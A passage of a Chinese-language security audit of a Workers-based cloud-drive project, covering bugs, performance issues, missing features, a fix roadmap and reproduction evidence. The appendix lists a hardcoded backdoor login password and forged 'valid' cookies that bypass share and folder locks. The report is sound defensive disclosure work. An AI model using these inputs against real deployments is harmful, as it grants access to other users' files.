**位置**：`src/storage/webdav.js:105-112`、`src/storage/telegram.js:60-68`、`src/worker.js:410-420`

```js
headers: { 'Content-Length': res.headers.get('Content-Length'), 'ETag': res.headers.get('ETag') }
```

`new Headers({ETag: undefined})` 在运行时得到 `ETag: "undefined"`（本地实测）。WebDAV/Telegram 经常不返回 `ETag`/`Content-Length`，会把非法值透传给客户端，可能造成响应头错误、下载截断或缓存异常。

**修复**：构造 Headers 前过滤 `null/undefined`；对 `Content-Length` 用 `String(value)` 并校验。

### B8. 管理员配额设置对管理员静默无效

**位置**：`src/data.js:166-170`、`src/worker.js:1047-1050`、`public/admin.html` 配额下拉

`setMaxStorageForUser` 带 `AND is_admin = 0`，但管理台允许选中管理员并提示“配额已更新”，实际 0 行变更且不报错。建议 UI 禁用管理员选项，或后端返回 `changes:0` 时给出明确提示。

### B9. 恢复逻辑与“多根目录”

**位置**：`src/data.js:814-821`、`src/data.js:774-812`、`src/data.js:249-270`

- `restoreItems` 中文件 `folder_id` 为 `NULL` 时不会回退到根目录（只有 `if (targetFolderId)` 分支），恢复后文件成为“无归属”行，任何列表都看不到。
- 目录 `parent_id` 为 `NULL` 且被删除时，恢复会把 `parent_id` 置回 `NULL` → 出现第二个根目录；`getRootFolder` 用 `db.get` 只取一条，另一棵根树永久不可见。
- `checkRestoreConflicts` 与 `restoreItems` 的根目录回退逻辑不一致（前者有 `else target=rootId`，后者没有）。
- `getRootFolder` 返回 null 时 `restoreItems` 直接 `root.id` 抛错。

**修复**：统一 `resolveRestoreParent()`；禁止 `parent_id NULL` 的非根目录（用 `is_root` 标记或唯一部分索引）；恢复时校验目标存在且属于当前用户。

### B10. 已删除目录仍可通过直链访问；搜索含已删除父级文件

**位置**：`src/data.js:273-275`（`getFolder` 不过滤 `is_deleted`）、`src/worker.js:589`、`src/data.js:344-385`

- 软删除的文件夹在知道 `encrypted_id` 时仍返回 200 + 路径（实测）。虽然子项被过滤，但目录名/结构仍暴露，且解锁逻辑照常运行。
- 搜索 CTE 计算了 `is_path_deleted` 却未使用（`data.js:353`），只按 `is_locked` 过滤；父目录已删除但子项未标删除的孤儿文件会出现在搜索结果里，点击后无法访问。

**修复**：`getFolder` 增加 `AND deleted_at IS NULL`；搜索增加 `fs.is_path_deleted = 0`；点击结果前校验父路径。

### B11. 名称/目录校验缺失，重复创建返回 500

**位置**：`src/worker.js:865-870`、`src/data.js:249-270`

`POST /api/folder/create` 不检查父目录归属/是否存在/是否锁定；重名时 `createFolder` 抛 `文件夹已存在`，路由未捕获 → `onError` 返回 500（前端只显示“创建失败”）。空名、超长名、纯空格、`/` 均可写入。建议统一校验 + 409 语义。

### B12. `addFile` 绑定 `undefined` 会抛错；`message_id` 存在碰撞窗口

**位置**：`src/data.js:179-199`、`src/worker.js:751`

- `thumb_file_id` 直接进入绑定参数（未 `|| null`）。当前调用方都传了 `null`，但任何新调用方漏传就会得到 `Provided value cannot be bound to SQLite parameter`（本地实测）。建议 `?? null` 统一归一化。
- `message_id = Date.now()*1000 + rand(0..999)`：同一毫秒内并发上传超过少量即可碰撞（PRIMARY KEY），概率虽低但会直接导致上传 500；建议 `crypto.randomUUID()` 或带用户/随机前缀的 ULID。

### B13. 大批量操作超过 SQL 变量上限、且 N+1 严重

**位置**：`src/data.js:452-465, 494-504, 218-224`、`src/worker.js:871-893, 904-911`

- 删除/软删除/查询把全部 ID 拼成 `IN (?,?,...)`；SQLite 默认变量上限 999（D1 同样有限制）→ 删除 >999 个文件的目录或清空大回收站会报 `too many SQL variables`。
- `softDeleteItems`/`unifiedDelete`/`moveItems` 对每个文件都单独查询 `isFolderPathLocked`（递归 CTE）或在循环中逐条 UPDATE → 100 文件≈100+ 次 D1 往返，接近 Worker 子请求/CPU 限制。
- `emptyTrash`/`cleanupTrash` 对每个文件夹调用 `getFolderDeletionData`，大回收站为 O(n²) 查询。

**修复**：分块（500/批）+ `db.batch()` 事务；一次 CTE 计算整棵子树；锁判定改为一次查询取回路径上的标记。

### B14. `zip.js` 细节缺陷（流式思路正确，仍有边界问题）

**位置**：`src/zip.js:19-146`

- ✅ 有效性验证通过（CRC 正确、UTF-8 文件名正确、中央目录偏移正确）。
- ❌ DOS 时间/日期写 0 → 解压显示 `1980-00-00`（实测），部分工具告警；建议写入合法 DOS 时间。
- ❌ 不支持 ZIP64：单文件 >4 GB 或 >65535 个文件时生成**损坏** ZIP，无提示。
- ❌ 某文件下载失败时只记日志，仍写入“已完成”的本地头/描述符，生成**内容截断但 CRC 匹配空内容**的条目，用户拿到损坏文件；应中止流并返回错误。
- ❌ 无 `Content-Length`、无断点/重试；大目录长时间占用 Worker CPU/时长。
- ❌ `zipPath` 未规范化（见 H8）；重复路径会生成重复条目。
- ❌ 未使用压缩（Store），流量/体积偏大（可接受，但应说明）。

### B15. 分享功能边界问题

**位置**：`src/worker.js:455-482`、`src/data.js:906-967`

- 文件夹分享页只列一层，子文件夹只能“打包下载”，不能下钻浏览；空文件夹打包直接 404「Folder is empty」，用户体验断裂。
- 自定义过期时间未校验（`customExpiresAt` 可为 `NaN` 或过去时间），可能导致分享创建即过期；`parseInt('abc')=NaN` 绑定 D1 报错。
- 分享密码 Cookie 只有 1 小时（`maxAge: 3600`），但分享可能永久有效；1 小时后同一“永久分享”再次要求密码，行为不一致。
- `createShareLink` 未限制密码长度/复杂度；无“访问次数/下载次数”统计；一个项目只能有一个分享，新建会覆盖旧链接且无提示。
- 已锁定目录中先前创建的分享：`/api/public/share` 仍返回文件夹元信息（名称/文件列表），只有下载被拦——与“锁定即不可见”的预期不一致。
- `cancelShare` 不校验目标是否存在，总是 `success:true`。

### B16. 前端错误处理与交互一致性

**位置**：`public/manager.js` 多处

- 上传冲突选择“取消”时：`failCount += queue.length - i; break`，随后仍提示“所有文件上传完成”（成功计数也照常），语义错误。
- 服务端常见的 413（空间不足）/403（锁定）/500 在 `executeUpload` 中被统一吞掉为“失败:1”，无具体原因。
- `loadFolder` 失败时只把 grid 替换成错误文本，列表视图仍是旧数据；`selectedItems` 已清空但 DOM 的 `.selected` 未清。
- 模态框只有“解锁”支持 ESC 关闭，其余（分享/移动/上传/预览/冲突）只能点按钮；冲突弹窗若用户按 ESC/点遮罩会永久挂起 Promise。
- `getDisplayName()` 把用户真实命名为 `root` 的文件夹显示为“根目录”。
- 大文本预览一次性拉全文件；缩略图对大图直接加载原图（无缩放），列表 1000+ 项时全量 DOM 重建。

### B17. 定时清理任务实际永远不会运行（回收站/Token 只增不减）

**位置**：`src/worker.js:1058-1091`（`scheduled` 处理器）、`wrangler.toml`（无 `[triggers] crons`）、`src/data.js:1093-1122`

- 代码实现了 `cleanupExpiredTokens` 与 `cleanupTrash`（30 天保留期），但 `wrangler.toml` 没有任何 Cron 配置；且项目以 Pages（`pages_build_output_dir`）方式部署，**Pages Functions 不支持 `scheduled` 事件**。结果是这两个清理函数在生产环境从不执行：
  - `auth_tokens` 只增不减（当前只在“再次使用过期 Token”时删除单条）；
  - 回收站删除的文件永久占用存储、永不真正释放，与 UI“30 天后自动清理”的隐含预期不符；
  - `cleanupTrash` 还依赖当前存储配置可用，否则静默失败。
- 另外数据库迁移依赖手动修改 `DEPLOY_VERSION`（`worker.js:21`）；忘记修改则新增列/索引不会生效，属于易错的人肉迁移机制。

**修复**：部署为 Worker 并配置 `[triggers] crons = ["0 3 * * *"]`，或使用外部定时器调用受保护的维护端点；把清理结果写入日志/指标；用版本化迁移表替代手动常量。

---

## 6. P3 可优化项（性能、架构、可维护性）

### O1. 数据层：没有使用事务与索引

- `database.batch()` 已实现但**全项目零调用**（`grep` 确认）。删除、移动、还原、合并均是“多条独立语句”，中途失败会留下半完成状态（例如文件已移走、文件夹未删除）。
- `schema.js` 中的索引（`idx_files_folder`、`idx_files_share` 等）**从未执行**；`initDB()` 不建索引 → 列表/搜索/分享查询全表扫描。建议在 `initDB` 内创建索引，并引入 `created_at` 等列的统一迁移表。
- 迁移仅有一条 `ALTER TABLE files ADD COLUMN tg_message_id`，且每次启动都执行并打印错误；没有版本化迁移机制（新列靠 `CREATE TABLE IF NOT EXISTS` 对旧库无效）。

### O2. 查询与渲染性能

- `getFolderPath` 逐级查询（N+1）；`isFolderPathLocked` 每个文件一次递归 CTE；`moveItems`/`softDeleteItems` 循环内多次查询。
- `searchItems` 的递归 CTE 从全部目录向下展开并 `GROUP BY`，目录多时成本线性放大；建议维护 `path`/闭包表或物化祖先链。
- 列表无分页/懒加载；搜索无防抖、无结果上限；`renderItems` 每次都重建全部节点。
- 上传完全串行（一次一个文件、一次一个文件夹创建），可改为 3~5 并发 + 失败重试。
- 缩略图接口返回**原始文件**（非 Telegram 才走 `thumb_file_id`），网格页会拉取整张原图；应在服务端做尺寸裁剪或使用图片转换服务，并加 `Cache-Control: private`。

### O3. 前端资源与构建

| 项 | 现状 | 建议 |
| --- | --- | --- |
| FontAwesome | 全部 CSS + 4 个 webfont，776 KB，且同时引用 `all.css` 与 `all.min.css` | 只打包用到的图标（SVG sprite/子集 webfont） |
| JS | `manager.js` 92 KB 未压缩；`jszip` 96 KB 全局加载（仅下载功能需要） | 懒加载 JSZip/FileSaver；esbuild 开启 `--minify --splitting` |
| 缓存 | 静态资源无 hash/版本查询串；部署后浏览器可能继续用旧 `manager.js` 调新 API | 文件名带 hash 或加 `?v=DEPLOY_VERSION` |
| 构建 | `--platform=node`（为 Worker 打包）、`--external:__STATIC_CONTENT_MANIFEST`（未使用）、无 lockfile | 改 `--platform=browser`/neutral；提交 `package-lock.json` + `npm ci` |
| 产物 | `dist-public.zip`（504 KB，含 `_worker.js` 与死文件）入库，由 CI 自动提交 | 改为 Release 附件/构建产物，不入库 |

### O4. 死代码与重复代码

- `src/schema.js`：完全未使用，且结构与真实库不一致（会误导后续维护）。
- `public/share-view.ejs`、`share-folder-view.ejs`、`share-password.ejs`、`share-error.ejs`：未被任何路由渲染（worker 用内联 `SHARE_HTML`），且引用了不存在的路由（`/share/auth/...`、`/share/thumbnail/...`）。
- `public/register.html_bak`：备份文件被部署分发。
- `public/utils.js`、`public/ui.js`、`public/file-operations.js`：无任何页面引用，与 `manager.js` 内联实现重复（且 `file-operations.js` 用 DEFLATE，行为已与主实现分叉）。
- `src/storage/s3.js` 的 `isR2Binding` 分支：`initStorage` 永远不会设置该字段，`this.bucket` 未定义，是“看似支持 R2、实际一用就崩”的死分支；`publicUrl` 配置读取后从未使用。
- `public/shares.js` 保留“需要在 worker.js 中补充路由”的过期注释（路由早已存在）。
- `scan.html` 与 `admin.html` 的扫描功能重复。

建议：删除以上文件/分支；把 `manager.js` 拆分回 `utils/ui/file-operations`（已经存在，只差接线），后端按 `routes/`、`services/` 拆分。

### O5. 可观测性与运维

- 无结构化日志（大量 `console.log/error` 混用，含中文与堆栈）；无请求 ID；无错误上报（Sentry 等）。
- 无健康检查端点（`/healthz`）；无指标（上传数、失败率、存储用量）。
- `onError` 把 `err.stack` 直接返回给非 API 请求（信息泄露）且向用户暴露 `/setup` 修复入口。
- 无告警：存储不可用、外部推送失败只打日志。

### O6. 配置与密钥管理

- `wrangler.toml` 明文提交 `SESSION_SECRET`、D1 database_id、KV id；项目名拼写 `cfilemanger`。
- 配置项散落三处：`wrangler.toml [vars]`、KV `config`、未文档化环境变量（`TG_BOT_TOKEN`、`TG_CHAT_ID`、`RESET_TOKEN`）。README 未说明任何一个。
- 建议：`wrangler secret put SESSION_SECRET`；KV 只存业务配置；启动时校验必需项并 fail-fast；增加配置版本号与迁移。

### O7. 存储抽象

- 下载不支持 HTTP Range/`If-None-Match`：视频进度条、断点续传、浏览器缓存全部失效；建议透传 `Range` 并返回 206，同时支持 `ETag`。
- 无 `head`/`exists`/`move` 能力，重命名/移动只能靠 DB；建议抽象出 `StorageDriver` 接口（`put/get/delete/list/head/move/range`）并逐后端实现。
- 无“切换后端后旧文件仍可读”的路由：`files.storage_type` 已存但下载永远用当前全局后端，管理员切换 S3→WebDAV 后历史文件全部 404。建议按 `storage_type` 选择驱动器，或迁移工具。
- 无连接测试/校验按钮，配置错误只能等用户上传时暴露。
- S3 请求未使用预签名 URL：大文件下载/上传全部经过 Worker，受 Worker 流量与请求时长限制；建议预签名直连。

### O8. API 设计

- 路由风格不统一（`/share/download/:token` vs `/download/proxy/:id` vs `/api/...`），`/upload`、`/login`、`/logout` 无 `/api` 前缀；错误码混用（400/500 返回业务错误）。
- 返回结构不一致：有的 `{success}`，有的裸数组，有的 `{contents,path}`；分页、过滤、排序参数缺失。
- 无 HEAD/OPTIONS、无 ETag、无 `Cache-Control` 策略；无 OpenAPI/接口文档；版本号只在常量里。
- `GET /api/admin/webdav` 返回 `[config]` 数组而 `POST` 接受对象或数组，属于历史包袱。

### O9. 测试、CI 与质量门禁

- 仓库**没有任何测试**（单元/集成/E2E）；CI 仅手动 `workflow_dispatch` 构建并提交 zip，不跑 lint/test，也不在 PR 上校验。
- 无 ESLint/Prettier/TypeScript/`npm audit`；依赖版本用 `^` 且无 lockfile，构建不可复现。
- 建议最小闭环：Vitest + Miniflare/D1 本地测试（锁、分享、移动、回收站为核心用例）、eslint、`npm ci`、构建产物校验。

### O10. 可维护性与产品化

- 单文件 1,091 行的路由 + 1,992 行的 `manager.js`，业务、UI、网络、状态混杂；大量“修复/新增/优化”注释与重复 try/catch。
- 中文注释简繁混用，README 与实现不一致（README 称“不支持文件夹下载”，但分享页有服务端流式 ZIP；登录页“保持登录”未实现；注册页是占位页但注册接口开放）。
- 无 i18n、无无障碍（aria/键盘导航/焦点管理）、移动端仅有一套 `@media` 粗略适配。
- 无 LICENSE/SECURITY/CONTRIBUTING/CHANGELOG。

---

## 7. 功能缺失清单（按优先级）

| 优先级 | 缺失能力 | 影响 |
| --- | --- | --- |
| P0 | 初始化关闭机制、默认账号强制改密、登录/分享/文件夹密码限流与锁定、会话管理（列表/强制下线/改密失效） | 直接安全风险 |
| P0 | 锁定路径的完整 ACL（读/写/下载/缩略图/搜索/移动/删除/合并/分享）、真实加密（可选） | 隐私承诺无法兑现 |
| P1 | 用户管理：禁用/启用、删除级联（含存储清理）、重置密码审计、注册开关/邀请码、注册验证码 | 运营与合规 |
| P1 | 孤儿数据与存储对账/清理任务；回收站保留期可配置且真正运行（Cron/外部触发） | 成本与一致性 |
| P1 | 分页/虚拟滚动、搜索防抖与结果上限、服务端排序过滤 | 大数据量可用性 |
| P1 | 分片/断点续传上传、直传（S3 预签名）、上传队列并发与重试、单文件大小限制与提示 | 大文件场景不可用（Workers 100 MB 请求限制） |
| P1 | 下载 Range/206、ETag/条件请求 | 视频拖动、断点续传、缓存 |
| P2 | 所有者端服务端 ZIP 下载（`zip.js` 已存在，只差路由与权限校验） | 大目录下载体验 |
| P2 | 分享：多链接/独立过期与密码/下载次数/子目录浏览/二维码/一键撤销全部 | 分享是核心功能 |
| P2 | 文件版本、回收站恢复冲突批量策略、批量重命名、移动端拖拽移动 | 效率 |
| P2 | 存储：后端健康检查、切换后端后历史文件可读、迁移/校验工具、R2 支持或删除死代码 | 可运维性 |
| P2 | 管理台：审计日志、用量图表、存储统计、任务中心 | 运营 |
| P2 | 预览：图片缩略图、PDF/Office/代码高亮、音视频流式（Range） | 体验 |
| P3 | 健康检查、指标、告警、错误上报、OpenAPI、单元/集成测试、国际化、无障碍、PWA | 工程质量 |

---

## 8. 修复路线图

### 阶段一：止血（P0，建议 24–48 小时内）

| # | 动作 | 验收标准 |
| --- | --- | --- |
| 1 | 删除 `SUPER_PASSWORD`/`RESET_TOKEN` 登录分支与 `/api/trigger-push` | 任意用户名 + 万能口令返回 401；相关关键字从代码/构建产物中消失 |
| 2 | 删除 WebDAV 外传代码与硬编码凭据 | 部署后无外部请求；`dist-public.zip` 重建且不含凭据 |
| 3 | 解锁凭证改签名/服务端会话 | 手工伪造 `=valid` 不再通过；分享/文件夹密码有失效时间 |
| 4 | 统一锁定路径校验（含缩略图、保存、删除/合并、子目录直读） | 锁定祖先下所有读/写/下载均需解锁；解锁后子目录可正常下载 |
| 5 | 软删除清空分享 + 分享查询过滤 `is_deleted` | 删除后旧链接 404；分享列表不再出现 |
| 6 | 封堵 `/setup`、取消默认账号、强密码/首登改密 | `/setup` 初始化后 404；无 `admin/admin` |
| 7 | 目标目录归属 + 环检测 + 递归 visited/深度上限 | 跨用户移动 400/403；移动自身子孙被拒；无无限循环 |
| 8 | 修复 B1/B2（文件夹冲突 SQL、rename 参数） | 回收站存在同名文件夹时重命名/移动/还原成功且操作对象正确 |

### 阶段二：加固（P1，1–2 周）

1. 登录/分享/文件夹密码限流（IP+账号滑动窗口）、失败锁定、审计日志；bcrypt 改 WebCrypto PBKDF2（异步、可调成本）。
2. 改密/重置/禁用用户时删除 `auth_tokens`；增加会话列表与强制下线；`remember` 真正生效；Cookie 加 `SameSite=Lax/Strict`。
3. 管理台全量输出转义（禁用 `innerHTML` 拼接）、加 CSP/X-Frame-Options/Referrer-Policy/nosniff；关闭匿名注册或加开关+邀请码。
4. 配置：TTL/版本失效、空值不覆盖密钥、API 脱敏、密钥入 secret。
5. 删除用户级联（先存储后 DB，可异步）+ 孤儿对账任务。
6. 文件名消毒 + 随机存储 Key + ZIP 路径规范化（同时解决 H2/H3 与 Zip Slip）。
7. 分享接口字段白名单；`getFolderContents` 区分“公开投影”和“内部视图”。

### 阶段三：质量与性能（P2/P3，1 个月内）

1. 引入版本化迁移 + 建索引 + 统一 `db.batch` 事务；大 ID 列表分块；锁判定合并为一次 CTE。
2. 分页/虚拟列表/搜索上限；前端拆分模块、懒加载 JSZip、资源 hash/minify、FontAwesome 子集化、提交 lockfile、`npm ci`。
3. 下载 Range/ETag；S3 预签名直传；服务端 ZIP 下载；多后端按 `storage_type` 路由或迁移工具。
4. 回收站保留期配置 + Cron（Pages 不支持 `scheduled`，需 Worker Cron/外部定时器）；`cleanupTrash`/`cleanupExpiredTokens` 真正运行。
5. 清理死代码（`schema.js`、EJS、`_bak`、未引用 JS、R2 死分支、`publicUrl`）、统一错误码/响应结构、补 OpenAPI。
6. 建立测试与 CI：核心用例（锁、分享、移动、回收站、配额、上传）、lint、构建校验、依赖审计。

---

## 9. 附录

### 附录 A. 复现环境与证据

**环境**：Node v22.22.3，`node:sqlite` 实现 D1 兼容层（`prepare/bind/run/first/all/batch`），加载 `npm run build` 生成的 `public/_worker.js`（真实产物），mock `CONFIG_KV`/`ASSETS`/`executionCtx`。

| 编号 | 复现命令/输入 | 输出 |
| --- | --- | --- |
| S1 | `POST /login` `username=alice&password=771571215.` | `302 /` + `Set-Cookie`；无需 alice 的真实密码 |
| S2 | `GET /api/public/share/<token>` 带 `Cookie: share_auth_<token>=valid` | `200` + `downloadUrl`（无 Cookie 时返回 `isLocked:true`） |
| S2 | `GET /api/folder/<enc(L)>` 带伪造 `folder_auth_<L>=valid` | `200`（正常 403） |
| S3 | 父目录加密后 `GET /api/folder/<enc(child)>` | `200`，返回子目录内容与完整路径 |
| S4 | 创建分享 → `softDeleteItems` → `getFileByShareToken` / `getActiveShares` | 仍可解析、仍出现在活跃分享列表 |
| S7 | `moveItems([A] → B)`（B 为 A 子目录） | 成功，形成 `A→B→A`；随后 `isFolderPathLocked` 60s 未返回 |
| S7 | `/api/move` 的目标为另一用户根目录 | `200 {"success":true}`，`files.folder_id` 变成他人目录 |
| B1 | 回收站存在同名文件夹时 `renameFolder` | `SQL 查询错误 ... no such column: message_id` → 500 |
| S3 | 删除未加密父目录 `P`（子目录 `C` 有密码） | `C.is_deleted=1`（锁被绕过） |
| H1 | 公开分享文件夹接口 | 返回 `file_id/user_id/tg_message_id/thumb_file_id/storage_type` |
| B14 | `createZipStream` 产物 + `zipfile.testzip()` | `None`（校验通过），但日期为 `(1980,0,0,0,0,0)`、不支持 ZIP64 |
| 构建 | `npm run build` | 成功，`public/_worker.js` 226.4 KB；无 lockfile |
| 比对 | GitHub API 拉取上游同名文件 `diff -q` | 全部 `identical`（问题属上游既有） |

> 复现脚本保留在审计环境 `/tmp/audit/`（未纳入仓库），包含 D1 模拟器、HTTP 测试、ZIP 校验。需要时可据此补充成正式测试用例（建议直接转为 Vitest/Miniflare 用例）。

### 附录 B. 关键问题定位索引

| 编号 | 主要位置 |
| --- | --- |
| S1 | `src/worker.js:498, 517-534, 547-553` |
| S2 | `src/worker.js:394, 623, 297/371/406/432/463/596/777` |
| S3 | `src/worker.js:589-605, 670-690, 694-760, 765-809`；`src/data.js:310-338, 387-404, 467-476, 508-560` |
| S4 | `src/data.js:467-505, 931-967` |
| S5 | `src/worker.js:500-515, 328`；`README.md` |
| S6 | `src/worker.js:60-108`；`dist-public.zip` 内 `public/_worker.js` |
| S7 | `src/worker.js:811-869`；`src/data.js:281-292, 310-330, 436-465, 575-648` |
| H1 | `src/data.js:6-8, 278-280, 364`；`src/worker.js:366-379` |
| H2 | `src/storage/s3.js:24-42`、`webdav.js:52-81`、`telegram.js:10-40`；`src/data.js:987-990` |
| H3 | `src/worker.js:733-757, 670-690`；`src/data.js:519-536, 594-610, 829-840` |
| H4 | `src/worker.js:555-565`；`public/admin.html:380-400`；`public/register.html` |
| H5 | `src/worker.js:323-357, 517-553, 851-863, 1035-1040`；`public/login.html:120` |
| H6 | `src/config.js:1-52`；`src/worker.js:970-1002`；`public/admin.html:324-343` |
| H7 | `src/data.js:112-116`；`src/worker.js:1042-1045`；`src/database.js:10-65` |
| H8 | `src/worker.js:739`；`src/data.js:261, 987-990`；`src/zip.js:120-160` |
| B4 | `src/storage/s3.js:150-185` |
| B5 | `src/storage/webdav.js:20-70, 168-235` |
| B6 | `src/storage/index.js:23-32`；`src/storage/telegram.js` |
| B7 | `src/storage/webdav.js:105-112`；`telegram.js:60-68` |
| B8 | `src/data.js:166-170`；`src/worker.js:1047-1050` |
| B9 | `src/data.js:249-270, 774-812, 814-845` |
| B10 | `src/data.js:273-275, 344-385` |
| B11 | `src/worker.js:865-870`；`src/data.js:249-270` |
| B12 | `src/data.js:179-199`；`src/worker.js:751` |
| B13 | `src/data.js:218-224, 452-465, 494-504`；`src/worker.js:871-893, 904-911` |
| B14 | `src/zip.js:19-146` |
| B15 | `src/worker.js:455-482`；`src/data.js:906-967` |
| B16 | `public/manager.js:626-672, 1708-1815` |
| B17 | `src/worker.js:1058-1091`；`wrangler.toml`；`src/data.js:1093-1122` |
| O1–O10 | 见第 6 章逐条 |

### 附录 C. 审计结论的边界

- 本报告不包含对 Cloudflare 平台行为（如 KV 全局一致性延迟、Workers CPU/子请求限额的具体阈值）的实测，仅按公开配额与代码路径推断影响。
- “存储 Key 串写”（H2）与“覆盖不回收”（H3）为代码路径推导，已在报告中给出确定性步骤；如需复现，建议用本地 WebDAV/ MinIO 环境跑一遍“上传→重命名→同名上传→下载”链路。
- 修复优先级基于单实例自用/小团队场景；若对外多租户运营，H1–H8 应全部提升为 P0。

---

## 10. 结语

该项目功能覆盖面（多存储后端、分享、回收站、文件夹密码、管理台、流式打包）在同类“Workers 网盘”中较完整，构建与部署文档也较清晰；但**安全边界依赖“前端不展示”，而非服务端强制**，加上历史遗留的硬编码后门逻辑与不一致的锁/分享生命周期，当前版本不适合直接对外提供服务。建议按“阶段一”先完成 8 项止血，再补测试与迁移机制；至少在上线前完成 S1–S7 与 H1–H5 的修复与回归验证。
